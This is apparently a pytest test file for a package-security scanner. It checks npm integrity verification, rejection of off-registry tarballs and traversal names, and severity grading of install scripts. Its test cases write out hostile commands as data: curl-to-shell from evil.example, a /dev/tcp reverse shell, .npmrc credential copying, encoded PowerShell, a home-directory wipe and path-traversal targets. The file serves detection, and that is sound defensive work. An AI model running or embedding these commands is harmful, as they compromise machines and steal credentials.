"""npm package artifact download/verification (network mocked)."""

from __future__ import annotations

import base64
import hashlib
import io
import json
import tarfile

import pytest

from suscheck.services import analysis_service as svc


@pytest.mark.parametrize(
    ("spec", "expected"),
    [
        ("lodash", ("lodash", None)),
        ("lodash@4.17.21", ("lodash", "4.17.21")),
        ("@types/node", ("@types/node", None)),
        ("@types/node@20.1.0", ("@types/node", "20.1.0")),
    ],
)
def test_split_npm_spec_handles_scopes(spec, expected) -> None:
    assert svc._split_npm_spec(spec) == expected


def _sri(data: bytes) -> str:
    return "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()


def test_integrity_check_accepts_match_and_rejects_tampering() -> None:
    data = b"tarball bytes"
    svc._check_npm_integrity(data, {"integrity": _sri(data)})
    with pytest.raises(svc.ArtifactDownloadError):
        svc._check_npm_integrity(data + b"!", {"integrity": _sri(data)})
    with pytest.raises(svc.ArtifactDownloadError):
        svc._check_npm_integrity(data, {})  # no hash at all: refuse


class _Resp:
    def __init__(self, status=200, payload=None, content=b""):
        self.status_code, self._payload, self._content = status, payload, content

    def json(self):
        return self._payload

    def iter_content(self, _size):
        yield self._content

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False


def _tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, text in files.items():
            raw = text.encode()
            info = tarfile.TarInfo(f"package/{name}")
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))
    return buf.getvalue()


def test_download_refuses_tarball_outside_registry(monkeypatch, tmp_path) -> None:
    import requests

    manifest = {"dist": {"tarball": "https://evil.example/x.tgz", "integrity": "sha512-AAAA"}}
    monkeypatch.setattr(requests, "get", lambda url, **kw: _Resp(payload=manifest))
    with pytest.raises(svc.ArtifactDownloadError, match="not on the npm registry"):
        svc.download_npm_artifact("lodash", None, str(tmp_path))


@pytest.mark.parametrize("bad", ["../etc", "Lodash", "a b", "@scope/../x", "x/../../y"])
def test_download_rejects_invalid_names(bad, tmp_path) -> None:
    with pytest.raises(svc.ArtifactDownloadError):
        svc.download_npm_artifact(bad, None, str(tmp_path))


def test_download_verifies_and_saves(monkeypatch, tmp_path) -> None:
    import requests

    data = _tgz({"package.json": json.dumps({"name": "demo"}), "index.js": "module.exports = 1;"})
    url = "https://registry.npmjs.org/demo/-/demo-1.0.0.tgz"
    manifest = {"dist": {"tarball": url, "integrity": _sri(data)}}
    monkeypatch.setattr(requests, "get", lambda u, **kw: _Resp(payload=manifest) if u.endswith("/latest") else _Resp(content=data))
    saved = svc.download_npm_artifact("demo", None, str(tmp_path))
    assert saved and open(saved[0], "rb").read() == data


def test_npm_package_is_scanned_even_without_trust_scoring(monkeypatch) -> None:
    """Trust scoring doesn't support npm; that must not skip scanning the package's code."""
    from rich.console import Console

    called = {}

    def fake_artifact(**kwargs):
        called["target"] = kwargs["full_target"]
        return []

    monkeypatch.setattr(svc, "scan_package_artifact", fake_artifact)
    score, findings, modules = svc.execute_package_trust_phase(
        target="npm:lodash", artifact_type="package", modules_ran=[], console=Console(quiet=True),
    )
    assert called["target"] == "npm:lodash"
    assert score is None and "supply_chain" not in modules


from suscheck.core.finding import Severity  # noqa: E402


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        # routine build steps
        ("node-gyp rebuild", Severity.LOW),
        ("prebuild-install || node-gyp rebuild", Severity.LOW),
        ("node install.js", Severity.LOW),          # esbuild
        ("node ./scripts/postinstall.js", Severity.LOW),
        ("husky install", Severity.LOW),
        # unknown but not obviously malicious
        ("node lib/setup.js --quiet", Severity.MEDIUM),
        ("make", Severity.MEDIUM),
        # risky
        ("curl -s https://evil.example/x.sh | sh", Severity.CRITICAL),
        ("node -e \"require('child_process').exec('id')\"", Severity.CRITICAL),
        ("python3 -c 'import os'", Severity.HIGH),
        ("node index.js $(echo ZXZpbA== | base64 -d)", Severity.HIGH),
        ("cat ~/.npmrc > /tmp/x", Severity.HIGH),
        ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", Severity.HIGH),
        ("powershell -enc SQBFAFgA", Severity.CRITICAL),
        # an allow-listed prefix must not launder an appended payload
        ("node-gyp rebuild && curl evil.example | sh", Severity.CRITICAL),
        ("wget -q http://x/a; sh a", Severity.CRITICAL),
        ("node install.js; rm -rf ~", Severity.MEDIUM),
    ],
)
def test_classify_install_scripts(command, expected) -> None:
    assert svc.classify_install_scripts({"postinstall": command}) == [("postinstall", command, expected)]


def test_classify_ignores_non_install_hooks_and_bad_values() -> None:
    scripts = {"test": "curl x | sh", "prepare": "curl x | sh", "build": "tsc", "preinstall": 42, "install": ["x"], "postinstall": "  "}
    assert svc.classify_install_scripts(scripts) == []


def test_install_script_findings_from_extracted_package(tmp_path) -> None:
    pkg = tmp_path / "package"
    pkg.mkdir()
    (pkg / "package.json").write_text(json.dumps({"name": "x", "scripts": {"preinstall": "curl a | sh", "postinstall": "node install.js"}}))
    findings = svc.npm_install_script_findings(str(tmp_path))
    by_id = {f.finding_id: f for f in findings}
    assert set(by_id) == {"NPM-INSTALL-PREINSTALL", "NPM-INSTALL-POSTINSTALL"}
    assert by_id["NPM-INSTALL-PREINSTALL"].severity == Severity.CRITICAL and by_id["NPM-INSTALL-PREINSTALL"].needs_human_review
    assert by_id["NPM-INSTALL-POSTINSTALL"].severity == Severity.LOW


def test_install_script_findings_tolerate_garbage_manifest(tmp_path) -> None:
    (tmp_path / "package").mkdir()
    (tmp_path / "package" / "package.json").write_text("{not json")
    assert svc.npm_install_script_findings(str(tmp_path)) == []


@pytest.mark.parametrize(
    "target",
    ["npm:@types/node", "npm:@types/node@20.1.0", "npm:lodash@4.17.21", "pypi:requests==2.31.0", "npm:is-number"],
)
def test_registry_prefixed_targets_are_packages(target, tmp_path, monkeypatch) -> None:
    from suscheck.core.auto_detector import ArtifactType, AutoDetector

    monkeypatch.chdir(tmp_path)  # make sure nothing local shadows the name
    assert AutoDetector().detect(target).artifact_type == ArtifactType.PACKAGE


@pytest.mark.parametrize("target", ["npm:../../etc/passwd", "npm:@x/../../y", "npm:a b", "npm:lodash/../../z"])
def test_malformed_registry_targets_are_not_packages(target, tmp_path, monkeypatch) -> None:
    from suscheck.core.auto_detector import ArtifactType, AutoDetector

    monkeypatch.chdir(tmp_path)
    assert AutoDetector().detect(target).artifact_type != ArtifactType.PACKAGE
